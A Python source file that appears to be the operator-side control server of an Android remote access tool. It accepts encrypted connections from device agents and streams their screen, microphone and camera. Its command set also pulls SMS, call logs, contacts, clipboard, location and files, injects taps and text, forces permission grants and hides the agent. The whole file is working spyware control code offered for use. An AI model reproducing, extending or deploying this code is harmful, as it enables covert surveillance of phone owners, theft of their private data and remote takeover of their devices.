#!/usr/bin/env python3
"""Encrypted link between the panel and the device agents.

Frame: 4-byte big-endian length, then AES-GCM(12-byte nonce + ciphertext) over
[type][chan_hi][chan_lo][body]. Types mirror Net.java.

Queues are separated by class of traffic:
  audio -> own queue, never dropped while under the cap
  cam   -> own queue, oldest dropped past the cap
  bulk  -> screen frames, size 3, oldest dropped
so a burst of screen frames can never starve the microphone or the camera.
"""

import base64
import os
import queue
import socket
import struct
import threading
import time

from cryptography.hazmat.primitives.ciphers.aead import AESGCM

CMD, RESP, STREAM, PING, PONG, FILE, HELLO, AUDIO, CAM = 1, 2, 3, 4, 5, 6, 7, 8, 9
MAX_FRAME = 8 << 20

AUDIO_CAP = 200
CAM_CAP = 24
BULK_CAP = 3


class Device:

    def __init__(self, sock, addr, link):
        self.sock = sock
        self.addr = "%s:%d" % addr[:2]
        self.link = link
        self.model = "?"
        self.info = {}
        self.alive = True

        self.wlock = threading.Lock()      # writes
        self.rlock = threading.Lock()      # chan allocation + pending registration
        self.pending = {}
        self.files = {}                    # chan -> open file handle
        self.files_lock = threading.Lock()

        self.audio = queue.Queue(maxsize=AUDIO_CAP)
        self.cam = queue.Queue(maxsize=CAM_CAP)
        self.bulk = queue.Queue(maxsize=BULK_CAP)

        self.dropped = 0
        self.received = 0
        self.on_frame = None

        threading.Thread(target=self._read, daemon=True).start()

    # ------------------------------------------------------------------ reader

    def _read(self):
        f = self.sock.makefile("rb")
        try:
            while self.alive:
                head = f.read(4)
                if len(head) < 4:
                    break
                n = struct.unpack(">I", head)[0]
                if n <= 0 or n > MAX_FRAME:
                    break
                blob = f.read(n)
                if len(blob) < n:
                    break
                p = self.link.open(blob)
                if len(p) < 3:
                    continue
                typ, chan = p[0], (p[1] << 8) | p[2]
                body = p[3:]
                self.received += len(body)

                if typ == HELLO:
                    self.model = body.decode("utf-8", "replace")
                    self.link.emit("connect", self)
                elif typ == PING:
                    self.send(PONG, 0, b"")
                elif typ == RESP:
                    box = self.pending.pop(chan, None)
                    if box is not None:
                        box["data"] = body
                        box["done"].set()
                    self.link.emit("text", self, chan, body.decode("utf-8", "replace"))
                elif typ == FILE:
                    with self.files_lock:
                        fh = self.files.get(chan)
                    if fh is not None:
                        try:
                            fh.write(body)
                        except Exception:
                            pass
                elif typ == STREAM:
                    self._put(self.bulk, body)
                    self.link.emit("frame", self, body)
                elif typ == AUDIO:
                    self._put(self.audio, body)
                    self.link.emit("audio", self, body)
                elif typ == CAM:
                    self._put(self.cam, body)
                    self.link.emit("cam", self, body)
        except Exception:
            pass
        finally:
            self.alive = False
            with self.files_lock:
                for fh in self.files.values():
                    try:
                        fh.close()
                    except Exception:
                        pass
                self.files.clear()
            self.link.emit("disconnect", self)
            try:
                self.sock.close()
            except Exception:
                pass

    def _put(self, q, body):
        try:
            q.put_nowait(body)
        except queue.Full:
            self.dropped += 1
            try:
                q.get_nowait()
                q.put_nowait(body)
            except Exception:
                pass

    # ------------------------------------------------------------------ writer

    def send(self, typ, chan, body):
        if not self.alive:
            return
        blob = self.link.seal(typ, chan, body)
        with self.wlock:
            try:
                self.sock.sendall(struct.pack(">I", len(blob)) + blob)
            except Exception:
                self.alive = False

    def _chan(self):
        return self.link.chan()

    def _register(self, chan, timeout):
        box = {"done": threading.Event(), "data": b""}
        self.pending[chan] = box
        return box

    # ----------------------------------------------------------------- request

    def request(self, cmd, timeout=25.0):
        with self.rlock:
            chan = self._chan()
            box = self._register(chan, timeout)
        try:
            self.send(CMD, chan, cmd.encode("utf-8"))
            if not box["done"].wait(timeout):
                return None
            return box["data"].decode("utf-8", "replace")
        finally:
            self.pending.pop(chan, None)

    # ------------------------------------------------------------------- files

    def get_file(self, path, dest, timeout=180.0):
        """Pull a remote file. Frames arrive on this chan only."""
        with self.rlock:
            chan = self._chan()
            box = self._register(chan, timeout)
        tmp = dest + ".part"
        try:
            with open(tmp, "wb") as fh:
                with self.files_lock:
                    self.files[chan] = fh
                self.send(CMD, chan, ("file.get " + path).encode("utf-8"))
                ok = box["done"].wait(timeout)
                with self.files_lock:
                    self.files.pop(chan, None)
            if not ok or not os.path.exists(tmp):
                if os.path.exists(tmp):
                    os.remove(tmp)
                return None
            os.replace(tmp, dest)
            return dest
        finally:
            self.pending.pop(chan, None)

    def put_file(self, src, remote_name, chunk=64 * 1024):
        """Push a local file. The same chan is reused for the command and the
        chunks, which is what Ops.open() keys its stream on."""
        with self.rlock:
            chan = self._chan()
            box = self._register(chan, 25.0)
        try:
            self.send(CMD, chan, ("file.put %s 0" % remote_name).encode("utf-8"))
            if not box["done"].wait(25.0) or box["data"] != b"ready":
                return False
            sent = 0
            with open(src, "rb") as fh:
                while True:
                    part = fh.read(chunk)
                    if not part:
                        break
                    self.send(FILE, chan, part)
                    sent += len(part)
                    time.sleep(0.002)
            ack = self.request("file.end")
            return sent > 0 and ack == "ok"
        finally:
            self.pending.pop(chan, None)

    # ------------------------------------------------------------------ queues

    def frame(self, timeout=6.0):
        try:
            return self.bulk.get(timeout=timeout)
        except queue.Empty:
            return None

    def cam_frame(self, timeout=4.0):
        try:
            return self.cam.get(timeout=timeout)
        except queue.Empty:
            return None

    def audio_frame(self, timeout=0.05):
        try:
            return self.audio.get(timeout=timeout)
        except queue.Empty:
            return None

    def drain(self):
        for q in (self.bulk, self.cam, self.audio):
            try:
                while True:
                    q.get_nowait()
            except queue.Empty:
                pass

    # ------------------------------------------------------------------ typed

    def info(self):   return self.request("info")
    def size(self):   return self.request("size")
    def batt(self):   return self.request("batt")
    def sms(self, box="inbox"): return self.request("sms " + box, 45)
    def calls(self):  return self.request("calls", 45)
    def contacts(self): return self.request("contacts", 60)
    def clip(self):   return self.request("clip")
    def loc(self):    return self.request("loc", 30)
    def ip(self):     return self.request("ip")
    def perm(self):   return self.request("perm")
    def ls(self, path): return self.request("ls " + path, 40)
    def tap(self, x, y): return self.request("input.tap %d %d" % (int(x), int(y)), 15)
    def long_press(self, x, y): return self.request("input.long %d %d" % (int(x), int(y)), 15)
    def swipe(self, a, b, c, d): return self.request("input.swipe %d %d %d %d" % (a, b, c, d), 15)
    def text(self, v): return self.request("input.text " + v, 15)
    def key(self, c): return self.request("input.key %s" % c, 15)
    def grant(self):  return self.request("grant", 30)
    def hide(self, on=True): return self.request("hide %s" % ("true" if on else "false"))
    def screen_start(self): return self.request("screen.start", 25)
    def screen_stop(self):  return self.request("screen.stop")
    def mic_start(self):    return self.request("mic.start", 20)
    def mic_stop(self):     return self.request("mic.stop")
    def cam_start(self):    return self.request("cam.start", 20)
    def cam_stop(self):     return self.request("cam.stop")
    def cam_flip(self):     return self.request("cam.flip", 25)
    def outbox(self): return self.request("outbox", 25)
    def kill(self):   return self.request("kill")

    def close(self):
        self.alive = False
        try:
            self.sock.shutdown(socket.SHUT_RDWR)
        except Exception:
            pass
        try:
            self.sock.close()
        except Exception:
            pass


class Link:

    def __init__(self, key, on_event=None):
        raw = base64.b64decode(key)
        if len(raw) != 32:
            raise ValueError("key must be 32 bytes, base64 encoded")
        self.aead = AESGCM(raw)
        self.on_event = on_event or (lambda *a: None)
        self.devices = {}
        self.srv = None
        self.running = False
        self._chan = 1
        self._lock = threading.Lock()

    def emit(self, *a):
        try:
            self.on_event(*a)
        except Exception:
            pass

    def chan(self):
        with self._lock:
            self._chan = self._chan % 60000 + 1
            return self._chan

    def seal(self, typ, chan, body):
        nonce = os.urandom(12)
        head = bytes([typ, (chan >> 8) & 0xFF, chan & 0xFF])
        return nonce + self.aead.encrypt(nonce, head + body, None)

    def open(self, blob):
        return self.aead.decrypt(blob[:12], blob[12:], None)

    def start(self, port, bind="0.0.0.0"):
        if self.running:
            return
        self.srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.srv.bind((bind, port))
        self.srv.listen(16)
        self.running = True
        threading.Thread(target=self._accept, daemon=True).start()

    def _accept(self):
        while self.running:
            try:
                sock, addr = self.srv.accept()
            except Exception:
                break
            try:
                sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 1 << 18)
            except Exception:
                pass
            old = self.devices.get("%s:%d" % addr[:2])
            if old is not None:
                old.close()
            d = Device(sock, addr, self)
            self.devices[d.addr] = d

    def stop(self):
        self.running = False
        try:
            self.srv.close()
        except Exception:
            pass
        for d in list(self.devices.values()):
            d.close()
        self.devices.clear()